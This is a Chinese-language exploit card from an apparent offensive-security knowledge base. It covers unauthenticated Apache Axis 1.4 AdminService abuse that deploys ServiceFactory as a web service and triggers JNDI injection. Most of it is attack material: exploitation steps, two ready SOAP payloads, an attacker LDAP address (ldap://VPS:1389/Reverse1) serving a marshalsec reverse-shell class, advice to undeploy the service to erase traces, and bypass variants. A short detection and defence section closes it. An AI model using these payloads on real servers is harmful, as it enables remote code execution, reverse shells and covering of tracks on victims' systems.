---
id: web-java-component-axis14-adminservice-servicefactory-jndi-lookup
title: Axis 1.4 AdminService 未授权部署默认类 org.apache.axis.client.ServiceFactory：getService 的 context.lookup 触发 JNDI 注入执行任意类
type: scenario
domain: web
path: web/java/component
technique: axis14-adminservice-servicefactory-jndi-lookup
tags:
- java
- axis
- web-service
- adminservice
- jndi
- ldap
- marshalsec
- rce
cve: []
affected_versions: Apache Axis 1.4（原文明确）
severity: critical
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-22'
verification:
  verified_by: verifier-V998
  verified_at: '2026-11-22T00:23:51+08:00'
  notes: 已对照原文及6张图核对：AdminService enableRemoteAdmin=true 前提、deploy.wsdd、AdminClient 部署、ServiceFactory.getService 中 environment.get(jndiName) 后 context.lookup（图03）、/axis/services 出现 test1Service 与 getService（图04）、getService SOAP 传 ldap://VPS:1389/Reverse1、marshalsec LDAPRefServer（图05）、nc 收到 tomcat8 反弹 shell（图06）、undeployment 清理均与原文一致。affected_versions 保留 Apache Axis 1.4（原文明确）。dedup_review 对比成立：同 AdminService 入口的写文件卡 sink 为业务类 FileUtil，本卡为默认 jar 的 ServiceFactory JNDI，非同链；dup-scan 无 pair；内部链接均存在。
url: /docs/web/java/component/web-java-component-axis14-adminservice-servicefactory-jndi-lookup/
draft: false
kb_aliases:
- Axis 1.4 AdminService 未授权
- Axis JNDI 注入
- ServiceFactory.getService
- org.apache.axis.client.ServiceFactory
- axis adminservice jndi
- enableRemoteAdmin
---

## 一句话结论

当 Axis 1.4 的 `AdminService` 开启远程管理（`enableRemoteAdmin=true`）且未做有效认证时，攻击者可用 WSDD `deployment` 把 Axis 自带的 `org.apache.axis.client.ServiceFactory` 注册成一个 `java:RPC` WebService；该类 `getService(Map)` 会对 environment 中的 `jndiName` 执行 `context.lookup()`，调用时传入 `ldap://攻击者/...` 即可触发 JNDI 注入，由恶意 LDAP 服务返回远程引用并加载攻击者类，最终执行任意代码/反弹 shell——不需要应用 classpath 中存在可写文件等业务方法，默认 jar 里就有可用 sink。

## 原理

- **AdminService 动态部署**：Axis 1.4 的 `AdminService`（`org.apache.axis.utils.Admin`）接受 WSDD `deployment` 消息，在运行期把任意类的公有方法安装成 WebService：`<service provider="java:RPC"><parameter name="className" value="..."/><parameter name="allowedMethods" value="*"/>`。当 `enableRemoteAdmin=true` 且无认证时，这等价于让攻击者选择 classpath 中任意类作为 SOAP 服务。
- **默认 jar 中的 JNDI sink**：`org.apache.axis.client.ServiceFactory` 的 `getService(Map environment)` 会读取 environment 的 `jndiName` 并执行 JNDI `context.lookup(jndiName)`。该 `environment` 可由 SOAP 请求以 `apachesoap:Map` 传入，因此攻击者无需依赖业务代码，直接利用 Axis 自带类即可。
- **JNDI 注入为何能执行代码**：JNDI lookup 指向攻击者控制的 LDAP/RMI 服务时，服务端可返回 `Reference`/序列化对象，客户端按 `javaCodeBase`/`javaFactory` 或反序列化 gadget 加载并实例化攻击者类，触发 `static` 初始化块或构造器/`getObjectInstance` 中的命令执行（如 marshalsec 的 LDAP 服务端返回 `Reverse1` 反弹载荷）。是否成功取决于目标 JDK 的 JNDI 远程 codebase 限制或可用 gadget，属于经典 JNDI 注入条件。
- **与写文件路线的区别**：既有利用是把应用业务类（如文件写入工具）暴露成 WebService 后写 JSP；本文路线是部署 Axis 自己的 `ServiceFactory` 并走 JNDI，适用于「业务 classpath 没有可用方法/写文件失败」的目标，攻击面在默认 jar。
- **前提与可控点**：`AdminService` 的 `enableRemoteAdmin` 为 true（`deploy.wsdd` 中显式配置或默认开启远程管理）、部署的 `deploy.wsdd` 已生效（`AdminClient deploy.wsdd` 刷新配置）；SOAP 服务名、`jndiName`、LDAP 服务地址均攻击者可控；攻击后可用 `undeployment` 卸载服务清理痕迹。

## 触发条件

- 目标部署 Apache Axis 1.4，`/axis/services/AdminService`（或 AxisServlet 路由）可访问；
- `enableRemoteAdmin=true` 且 AdminService 未启用认证/访问控制；
- 目标可出网访问攻击者的 LDAP/RMI 服务，或网络策略允许；
- 目标 JDK 的 JNDI 允许远程 codebase 或存在可用于反序列化的 gadget（按目标版本确认）；
- Axis 自带 `axis.jar`（`org.apache.axis.client.ServiceFactory`）在 classpath 中。

## 利用步骤

1. 确认 `/axis/services` 列出 `AdminService`/`Version`，并确认远程管理开启。
2. 向 `AdminService` 发送 WSDD `deployment` SOAP，把 `org.apache.axis.client.ServiceFactory` 注册为 `java:RPC` 服务（如 `test1Service`，`allowedMethods=*`）。
3. 启动恶意 JNDI 服务（如 marshalsec LDAP，返回远程类/反弹 shell 载荷），记录 `ldap://VPS:1389/Reverse1`。
4. 向 `/axis/services/test1Service` 发送 SOAP，调用 `getService`，environment Map 中 `jndiName` 填恶意 LDAP 地址。
5. 目标完成 JNDI lookup 并加载远程类，执行命令/反弹 shell，获得权限。
6. 用 `undeployment` SOAP 卸载 `test1Service` 清理部署痕迹。

## PoC

部署服务（结构）：

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Body>
    <ns1:deployment xmlns:ns1="http://xml.apache.org/axis/wsdd/">
      <ns1:service name="test1Service" provider="java:RPC">
        <ns1:parameter name="className" value="org.apache.axis.client.ServiceFactory"/>
        <ns1:parameter name="allowedMethods" value="*"/>
      </ns1:service>
    </ns1:deployment>
  </soapenv:Body>
</soapenv:Envelope>
```

调用 JNDI：

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Body>
    <buil:getService xmlns:buil="http://build.antlr">
      <environment xmlns:apachesoap="http://xml.apache.org/xml-soap"
                   xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/"
                   xsi:type="apachesoap:Map">
        <item><key xsi:type="soapenc:string">jndiName</key>
              <value xsi:type="soapenc:string">ldap://VPS:1389/Reverse1</value></item>
      </environment>
    </buil:getService>
  </soapenv:Body>
</soapenv:Envelope>
```

```text
# 服务端（攻击者）：marshalsec 启动 LDAP 返回 Reverse1 载荷
# 目标端：/axis/services/test1Service 收到上述 SOAP 后 context.lookup("ldap://VPS:1389/Reverse1")
# 成功后反弹 shell；清理：AdminService 发 undeployment <service name="test1Service"/>
```

## 变体与关联

- 关联：同一 AdminService 入口、改为部署应用业务类写 JSP 的路线见 [[web-java-component-axis14-adminservice-deploy-classpath-method-file-write]]（同入口不同 sink；本文路线适用于业务 classpath 无可用方法/写文件失败的场景）。
- 关联：JNDI 注入与高版本 JDK 绕过见 [[web-java-deserialization-jndi-tomcat-memoryuserdatabasefactory-pathname-write]]；Axis2 控制台 AAR 上传见 [[web-java-component-tomcat-invoker-servlet-axisadmin-aar-upload-rce]]。
- 变体：`jndiName` 可指向 RMI 服务或其他 JNDI provider；若目标 JDK 限制远程 codebase，可换用序列化 gadget/LDAP 反序列化路线；若 AdminService 仅内网可达，可先用 XXE/SSRF 打通（见既有 Axis 卡的 XXE SSRF 链）。
- 边界：`enableRemoteAdmin=false`、AdminService 有认证、目标无法出网访问 LDAP、JDK 已启用 `trustURLCodebase=false` 且无 gadget、或 Axis 非 1.4 时失效。

## 检测与防御

- 检测：`/axis/services/AdminService` 出现 deployment/undeployment SOAP；`/axis/services` 列表新增 `test1Service`/`ServiceFactory` 类服务；出站 LDAP/RMI 连接（1389/1099）与异常 JNDI lookup；应用日志中出现 `org.apache.axis.client.ServiceFactory` 服务调用。
- 防御：删除/禁用 Axis 1.4 AdminService 与远程管理（`enableRemoteAdmin=false`），对管理服务加认证并限制内网访问；升级/替换停止维护的 Axis 1.4；JDK 升级并设置 `com.sun.jndi.ldap.object.trustURLCodebase=false` 等限制；网络侧限制服务器出站 LDAP/RMI；监控 WSDD 部署与未知 WebService。
